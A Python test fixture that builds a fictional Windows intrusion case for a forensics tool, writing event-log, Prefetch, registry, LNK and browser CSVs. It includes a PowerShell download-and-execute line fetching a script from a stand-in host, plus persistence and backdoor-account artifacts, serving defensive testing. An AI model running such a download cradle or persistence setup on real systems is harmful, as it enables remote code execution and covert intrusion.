"""A small, fictional Windows case for Mimir tests: CSVs in the layouts the EZ tools write, imported as usual.

Story (2026-11-20, UTC, host WS-0117):
  08:00-09:30  alice works normally (interactive logon, Word, a document)
  09:50        40 failed logons for "administrator" from 185.220.101.7 (noise for the users below)
  10:00        mojo logs on over RDP from 10.20.30.44
  10:03        downloads updater.exe with Chrome, 10:04 runs it (Prefetch, Amcache, BAM, UserAssist, ShimCache)
  10:04-10:06  persistence: service installed as LocalSystem, Run key, scheduled task
  10:10        suspicious PowerShell downloads a.ps1, Defender detects it
  10:15        creates account "support" and adds it to Administrators
  10:20        USB stick connected, 10:22 opens E:\\Secret\\clients.xlsx from it
  10:35        clears the Security log, 10:41 logs off
plus system noise (service logons, svchost / Office Prefetch, ShimCache entries).
"""

from __future__ import annotations

import csv
import json
from pathlib import Path

from dfir_processor.core.case import Case, CaseInfo
from dfir_processor.core.importer import import_csv

DAY = "2026-11-20"
MOJO_SID = "S-1-5-21-1111-2222-3333-1001"
ALICE_SID = "S-1-5-21-1111-2222-3333-1002"
SHA1 = "3f786850e387550fdab836ed7e6dc881de23001b"

EVTX_COLS = ["RecordNumber", "EventRecordId", "TimeCreated", "EventId", "Level", "Provider", "Channel", "ProcessId",
             "ThreadId", "Computer", "ChunkNumber", "UserId", "MapDescription", "UserName", "RemoteHost",
             "PayloadData1", "PayloadData2", "PayloadData3", "PayloadData4", "PayloadData5", "PayloadData6",
             "ExecutableInfo", "HiddenRecord", "SourceFile", "Keywords", "ExtraDataOffset", "Payload"]


def _ed(**kv) -> str:
    return json.dumps({"EventData": {"Data": [{"@Name": k, "#text": str(v)} for k, v in kv.items()]}})


def _ud(**kv) -> str:
    return json.dumps({"UserData": {"EventXML": {k: str(v) for k, v in kv.items()}}})


def _evtx_rows() -> list[dict]:
    rows = []

    def add(t, eid, channel, provider, payload="", user_id="", **cols):
        rows.append(dict(TimeCreated=f"{DAY} {t}.0000000", EventId=eid, Channel=channel, Provider=provider,
                         Computer="WS-0117", UserId=user_id, Payload=payload, **cols))

    sec = ("Security", "Microsoft-Windows-Security-Auditing")

    def logon(t, user, sid, ltype, lid, ip="-", ws="WS-0117", payload=True):
        add(t, 4624, *sec, _ed(TargetUserName=user, TargetDomainName="WORKGROUP", TargetUserSid=sid,
                              LogonType=ltype, TargetLogonId=lid, IpAddress=ip, WorkstationName=ws) if payload else "",
            UserName="WORKGROUP\\WS-0117$", RemoteHost=f"{ws} ({ip})", PayloadData1=f"Target: WORKGROUP\\{user}",
            PayloadData2=f"LogonType {ltype}", PayloadData3=f"LogonId: {lid}", MapDescription="Successful logon")

    def logoff(t, user, sid, ltype, lid):
        add(t, 4634, *sec, _ed(TargetUserName=user, TargetDomainName="WORKGROUP", TargetUserSid=sid,
                              LogonType=ltype, TargetLogonId=lid),
            PayloadData1=f"Target: WORKGROUP\\{user}", PayloadData2=f"LogonType {ltype}", PayloadData3=f"LogonId: {lid}")

    # system noise all day
    for h in range(7, 12):
        for m in (0, 15, 30, 45):
            logon(f"{h:02d}:{m:02d}:00", "SYSTEM", "S-1-5-18", 5, "0x3e7")
    # mojo's account is linked to a Microsoft account: the same SID, named by e-mail
    add("07:05:00", 4634, *sec, _ed(TargetUserName="mojo@example.com", TargetDomainName="MicrosoftAccount",
                                   TargetUserSid=MOJO_SID, LogonType=11, TargetLogonId="0x9f00"))
    # alice: normal work (this row uses only the PayloadData columns, no Payload JSON)
    logon("08:00:00", "alice", ALICE_SID, 2, "0x1a2b", payload=False)
    # the session manager logs every sign-in; LOCAL means at the machine, not RDP (as written by EvtxECmd)
    lsm = ("Microsoft-Windows-TerminalServices-LocalSessionManager/Operational",
           "Microsoft-Windows-TerminalServices-LocalSessionManager")
    add("08:00:02", 21, *lsm, _ud(User=r"WORKGROUP\alice", SessionID=1, Address="LOCAL"),
        UserName=r"WORKGROUP\alice", RemoteHost="LOCAL", PayloadData1="Session ID: 1")
    add("08:00:02", 22, *lsm, _ud(User=r"WORKGROUP\alice", SessionID=1, Address="LOCAL"),
        UserName=r"WORKGROUP\alice", RemoteHost="LOCAL")
    # fast user switching back to alice's console session
    add("09:00:00", 4778, *sec, _ed(AccountName="alice", AccountDomain="WORKGROUP", LogonID="0x1a2b",
                                   SessionName="Console", ClientName="Unknown", ClientAddress="LOCAL"))
    add("09:29:58", 23, *lsm, _ud(User=r"WORKGROUP\alice", SessionID=1), UserName=r"WORKGROUP\alice",
        PayloadData1="Session ID: 1")
    add("09:29:59", 24, *lsm, _ud(User=r"WORKGROUP\alice", SessionID=1, Address="LOCAL"),
        UserName=r"WORKGROUP\alice", RemoteHost="LOCAL", PayloadData1="Session ID: 1")
    # alice opens a Hyper-V VM's console: VMConnect uses the RDP client with the VM's GUID as the server name
    rdpc = ("Microsoft-Windows-TerminalServices-RDPClient/Operational", "Microsoft-Windows-TerminalServices-ClientActiveXCore")
    add("08:30:00", 1024, *rdpc, _ed(Name="Server Name", Value="3F6BA750-44F2-430D-8DC2-C03F4A6A9D42", CustomLevel="Info"),
        user_id=ALICE_SID, PayloadData1="Dest: 3F6BA750-44F2-430D-8DC2-C03F4A6A9D42")
    add("08:30:01", 1025, *rdpc, "", user_id=ALICE_SID)
    logoff("09:30:00", "alice", ALICE_SID, 2, "0x1a2b")
    # an RDP client reached the login screen but nobody logged on
    add("09:49:00", 1149, "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational",
        "Microsoft-Windows-TerminalServices-RemoteConnectionManager",
        _ud(Param1="administrator", Param2="WS-0117", Param3="185.220.101.7"), UserName=r"WS-0117\administrator",
        RemoteHost="185.220.101.7")
    # brute force against administrator
    for i in range(40):
        add(f"09:50:{i:02d}", 4625, *sec, _ed(TargetUserName="administrator", TargetDomainName="WS-0117",
                                             LogonType=3, IpAddress="185.220.101.7"),
            PayloadData1="Target: WS-0117\\administrator", PayloadData2="LogonType 3")
    # mojo over RDP
    add("10:00:00", 1149, "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational",
        "Microsoft-Windows-TerminalServices-RemoteConnectionManager",
        _ud(Param1="mojo", Param2="WORKGROUP", Param3="10.20.30.44"), UserName="WORKGROUP\\mojo",
        RemoteHost="10.20.30.44")
    logon("10:00:05", "mojo", MOJO_SID, 10, "0x3c4d", ip="10.20.30.44", ws="ATTACKER-PC")
    add("10:00:07", 21, "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational",
        "Microsoft-Windows-TerminalServices-LocalSessionManager",
        _ud(User="WORKGROUP\\mojo", SessionID=2, Address="10.20.30.44"), UserName="WORKGROUP\\mojo",
        RemoteHost="10.20.30.44", PayloadData1="Session ID: 2")
    add("10:04:30", 7045, "System", "Service Control Manager",
        _ed(ServiceName="UpdaterSvc", ImagePath="C:\\Users\\mojo\\AppData\\Roaming\\updater.exe -svc",
            ServiceType="user mode service", StartType="auto start", AccountName="LocalSystem"),
        user_id=MOJO_SID, PayloadData1="Name: UpdaterSvc", PayloadData3="Account: LocalSystem",
        ExecutableInfo="C:\\Users\\mojo\\AppData\\Roaming\\updater.exe -svc")
    add("10:06:00", 4698, *sec, _ed(SubjectUserName="mojo", SubjectDomainName="WORKGROUP", SubjectUserSid=MOJO_SID,
                                   TaskName="\\Updater",
                                   TaskContent="<Task><Actions><Exec><Command>C:\\Users\\mojo\\AppData\\Roaming\\updater.exe"
                                               "</Command></Exec></Actions></Task>"))
    add("10:06:01", 106, "Microsoft-Windows-TaskScheduler/Operational", "Microsoft-Windows-TaskScheduler",
        _ed(TaskName="\\Updater", UserContext="WORKGROUP\\mojo"), UserName="WORKGROUP\\mojo",
        PayloadData1="Task: \\Updater")
    add("10:08:00", 4104, "Microsoft-Windows-PowerShell/Operational", "Microsoft-Windows-PowerShell",
        _ed(ScriptBlockText="Get-ChildItem C:\\Users\\mojo", Path=""), user_id=MOJO_SID)
    add("10:10:00", 4104, "Microsoft-Windows-PowerShell/Operational", "Microsoft-Windows-PowerShell",
        _ed(ScriptBlockText="IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')", Path=""),
        user_id=MOJO_SID)
    add("10:10:25", 1116, "Microsoft-Windows-Windows Defender/Operational", "Microsoft-Windows-Windows Defender",
        _ed(**{"Threat Name": "Trojan:PowerShell/Downloader", "Path": "file:_C:\\Users\\mojo\\Downloads\\a.ps1",
               "Detection User": "WORKGROUP\\mojo", "Process Name": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"}),
        UserName="Detection User: WORKGROUP\\mojo", ExecutableInfo="file:_C:\\Users\\mojo\\Downloads\\a.ps1",
        PayloadData1="Malware name: Trojan:PowerShell/Downloader")
    add("10:15:00", 4720, *sec, _ed(SubjectUserName="mojo", SubjectDomainName="WORKGROUP", SubjectUserSid=MOJO_SID,
                                   TargetUserName="support", TargetDomainName="WS-0117",
                                   TargetSid="S-1-5-21-1111-2222-3333-1005"))
    add("10:15:20", 4732, *sec, _ed(SubjectUserName="mojo", SubjectDomainName="WORKGROUP", SubjectUserSid=MOJO_SID,
                                   TargetUserName="Administrators", TargetDomainName="Builtin",
                                   MemberName="-", MemberSid="S-1-5-21-1111-2222-3333-1005"))
    add("10:20:00", 1006, "Microsoft-Windows-Partition/Diagnostic", "Microsoft-Windows-Partition",
        _ed(Model="SanDisk Cruzer Blade", SerialNumber="4C530001", Manufacturer="SanDisk"),
        user_id="S-1-5-18", PayloadData1="Model: SanDisk Cruzer Blade")
    # from inside the RDP session, mojo connects on to a file server (outgoing RDP)
    rdpc = ("Microsoft-Windows-TerminalServices-RDPClient/Operational", "Microsoft-Windows-TerminalServices-ClientActiveXCore")
    add("10:30:00", 1024, *rdpc, _ed(Name="Server Name", Value="FILESRV01", CustomLevel="Info"),
        user_id=MOJO_SID, PayloadData1="Dest: FILESRV01")
    add("10:30:01", 1025, *rdpc, "", user_id=MOJO_SID)
    add("10:30:01", 1102, *rdpc, _ed(Name="Server Name", Value="10.20.30.50", CustomLevel="Info"), user_id=MOJO_SID)
    add("10:33:00", 1026, *rdpc, _ed(Name="Disconnect Reason", Value="1", CustomLevel="Info"), user_id=MOJO_SID,
        PayloadData1="Disconnect Reason: User-initiated client disconnect")
    add("10:35:00", 1102, "Security", "Microsoft-Windows-Eventlog",
        _ud(SubjectUserName="mojo", SubjectDomainName="WORKGROUP", SubjectUserSid=MOJO_SID))
    add("10:40:00", 24, "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational",
        "Microsoft-Windows-TerminalServices-LocalSessionManager",
        _ud(User="WORKGROUP\\mojo", SessionID=2, Address="10.20.30.44"), UserName="WORKGROUP\\mojo")
    add("10:41:00", 23, "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational",
        "Microsoft-Windows-TerminalServices-LocalSessionManager",
        _ud(User=r"WORKGROUP\mojo", SessionID=2), UserName=r"WORKGROUP\mojo", PayloadData1="Session ID: 2")
    logoff("10:41:00", "mojo", MOJO_SID, 10, "0x3c4d")
    for i, r in enumerate(rows):
        r.setdefault("RecordNumber", i + 1)
    return rows


def _write(path: Path, cols: list[str], rows: list[dict]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with open(path, "w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=cols)
        w.writeheader()
        for r in rows:
            w.writerow({c: r.get(c, "") for c in cols})


def build_case(root: Path) -> Case:
    case = Case.create(Path(root), CaseInfo(case_number="2026-MIMIR", evidence_number="WS-0117",
                                            image_path=str(Path(root) / "WS-0117.E01")))
    o = case.ez_output
    stamp = "20261121090000"
    files = []

    _write(o / "evtx" / "EventLogs.csv", EVTX_COLS, _evtx_rows())
    files.append(("evtx", o / "evtx" / "EventLogs.csv"))

    pf = [("08:05:00", "\\VOLUME{01d8}\\PROGRAM FILES\\MICROSOFT OFFICE\\ROOT\\OFFICE16\\WINWORD.EXE"),
          ("10:04:02", "\\VOLUME{01d8}\\USERS\\MOJO\\DOWNLOADS\\UPDATER.EXE"),
          ("10:09:58", "\\VOLUME{01d8}\\WINDOWS\\SYSTEM32\\WINDOWSPOWERSHELL\\V1.0\\POWERSHELL.EXE")]
    pf += [(f"{h:02d}:{m:02d}:10", "\\VOLUME{01d8}\\WINDOWS\\SYSTEM32\\SVCHOST.EXE") for h in range(7, 12) for m in (5, 35)]
    _write(o / "prefetch" / f"{stamp}_PECmd_Output_Timeline.csv", ["RunTime", "ExecutableName"],
           [{"RunTime": f"{DAY} {t}", "ExecutableName": p} for t, p in pf])
    files.append(("prefetch", o / "prefetch" / f"{stamp}_PECmd_Output_Timeline.csv"))

    am_cols = ["ApplicationName", "ProgramId", "FileKeyLastWriteTimestamp", "SHA1", "IsOsComponent", "FullPath", "Name",
               "FileExtension", "ProductName", "Size", "Version"]
    _write(o / "amcache" / f"{stamp}_Amcache_UnassociatedFileEntries.csv", am_cols, [
        {"FileKeyLastWriteTimestamp": f"{DAY} 10:04:03", "SHA1": "0000" + SHA1, "IsOsComponent": "False",
         "FullPath": "c:\\users\\mojo\\downloads\\updater.exe", "Name": "updater.exe", "FileExtension": ".exe"},
        {"FileKeyLastWriteTimestamp": f"{DAY} 07:00:00", "SHA1": "0000" + "a" * 40, "IsOsComponent": "True",
         "FullPath": "c:\\windows\\system32\\svchost.exe", "Name": "svchost.exe"}])
    files.append(("amcache", o / "amcache" / f"{stamp}_Amcache_UnassociatedFileEntries.csv"))

    _write(o / "appcompat" / f"{stamp}_Windows10Creators_SYSTEM_AppCompatCache.csv",
           ["ControlSet", "CacheEntryPosition", "Path", "LastModifiedTimeUTC", "Executed", "Duplicate", "SourceFile"], [
               {"ControlSet": 1, "CacheEntryPosition": 0, "Path": "C:\\Users\\mojo\\Downloads\\updater.exe",
                "LastModifiedTimeUTC": f"{DAY} 10:03:15", "Executed": "NA"},
               {"ControlSet": 1, "CacheEntryPosition": 1, "Path": "C:\\Windows\\System32\\svchost.exe",
                "LastModifiedTimeUTC": "2026-10-01 03:00:00", "Executed": "NA"}])
    files.append(("appcompat", o / "appcompat" / f"{stamp}_Windows10Creators_SYSTEM_AppCompatCache.csv"))

    rc = ["HivePath", "HiveType", "Description", "Category", "KeyPath", "ValueName", "ValueType", "ValueData",
          "ValueData2", "ValueData3", "Comment", "Recursive", "Deleted", "LastWriteTimestamp", "PluginDetailFile"]
    _write(o / "registry" / f"{stamp}_RECmd_Batch_Kroll_Batch_Output.csv", rc, [
        {"HivePath": "C:\\Users\\mojo\\NTUSER.DAT", "Description": "UserAssist", "Category": "Program Execution",
         "ValueName": "C:\\Users\\mojo\\Downloads\\updater.exe", "ValueData": "Run Counter: 1",
         "ValueData2": f"Last Executed: {DAY} 10:04:02", "LastWriteTimestamp": f"{DAY} 10:04:02"},
        {"HivePath": "C:\\Windows\\System32\\config\\SYSTEM", "Description": "Background Activity Moderator (BAM)",
         "Category": "Program Execution", "KeyPath": f"ControlSet001\\Services\\bam\\State\\UserSettings\\{MOJO_SID}",
         "ValueName": "\\Device\\HarddiskVolume3\\Users\\mojo\\Downloads\\updater.exe",
         "ValueData": f"{DAY} 10:04:05", "LastWriteTimestamp": f"{DAY} 10:04:05"},
        {"HivePath": "C:\\Users\\mojo\\NTUSER.DAT", "Description": "Run (NTUSER)", "Category": "Autoruns",
         "KeyPath": "Software\\Microsoft\\Windows\\CurrentVersion\\Run", "ValueName": "Updater",
         "ValueData": "\"C:\\Users\\mojo\\AppData\\Roaming\\updater.exe\" -hidden",
         "LastWriteTimestamp": f"{DAY} 10:05:00"},
        {"HivePath": "C:\\Users\\alice\\NTUSER.DAT", "Description": "UserAssist", "Category": "Program Execution",
         "ValueName": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "ValueData": "Run Counter: 9",
         "ValueData2": f"Last Executed: {DAY} 08:05:00", "LastWriteTimestamp": f"{DAY} 08:05:00"}])
    files.append(("registry", o / "registry" / f"{stamp}_RECmd_Batch_Kroll_Batch_Output.csv"))

    lc = ["SourceFile", "SourceCreated", "SourceModified", "SourceAccessed", "TargetCreated", "TargetModified",
          "TargetAccessed", "FileSize", "DriveType", "VolumeSerialNumber", "VolumeLabel", "LocalPath", "NetworkPath",
          "CommonPath", "Arguments", "TargetIDAbsolutePath"]
    _write(o / "lnk" / f"{stamp}_LECmd_Output.csv", lc, [
        {"SourceFile": "C:\\Users\\mojo\\AppData\\Roaming\\Microsoft\\Windows\\Recent\\clients.xlsx.lnk",
         "SourceCreated": f"{DAY} 10:22:00", "SourceModified": f"{DAY} 10:25:00", "DriveType": "Removable storage media",
         "VolumeLabel": "CRUZER", "LocalPath": "E:\\Secret\\clients.xlsx"},
        {"SourceFile": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Recent\\Q3 report.docx.lnk",
         "SourceCreated": f"{DAY} 08:10:00", "SourceModified": f"{DAY} 08:10:00", "DriveType": "Fixed storage media (Hard drive)",
         "LocalPath": "C:\\Users\\alice\\Documents\\Q3 report.docx"}])
    files.append(("lnk", o / "lnk" / f"{stamp}_LECmd_Output.csv"))

    hist = "C:\\Users\\mojo\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\History"
    _write(o / "sqlite" / f"{stamp}_ChromiumBrowser_Downloads_History.csv",
           ["SourceFile", "ID", "StartTime", "EndTime", "TargetPath", "ReceivedBytes", "TotalBytes", "State", "URL",
            "MimeType"], [
               {"SourceFile": hist, "ID": 1, "StartTime": f"{DAY} 10:03:10", "EndTime": f"{DAY} 10:03:12",
                "TargetPath": "C:\\Users\\mojo\\Downloads\\updater.exe", "ReceivedBytes": 482304, "TotalBytes": 482304,
                "State": "Complete", "URL": "http://evil.example/updater.exe", "MimeType": "application/x-msdownload"}])
    _write(o / "sqlite" / f"{stamp}_ChromiumBrowser_HistoryVisits_History.csv",
           ["SourceFile", "ID", "URL", "Title", "VisitCount", "LastVisitTime"], [
               {"SourceFile": hist, "ID": 7, "URL": "http://evil.example/", "Title": "Updates",
                "VisitCount": 1, "LastVisitTime": f"{DAY} 10:02:50"}])
    files.append(("sqlite", o / "sqlite" / f"{stamp}_ChromiumBrowser_Downloads_History.csv"))
    files.append(("sqlite", o / "sqlite" / f"{stamp}_ChromiumBrowser_HistoryVisits_History.csv"))

    for module, path in files:
        import_csv(case, module, path)
    return case
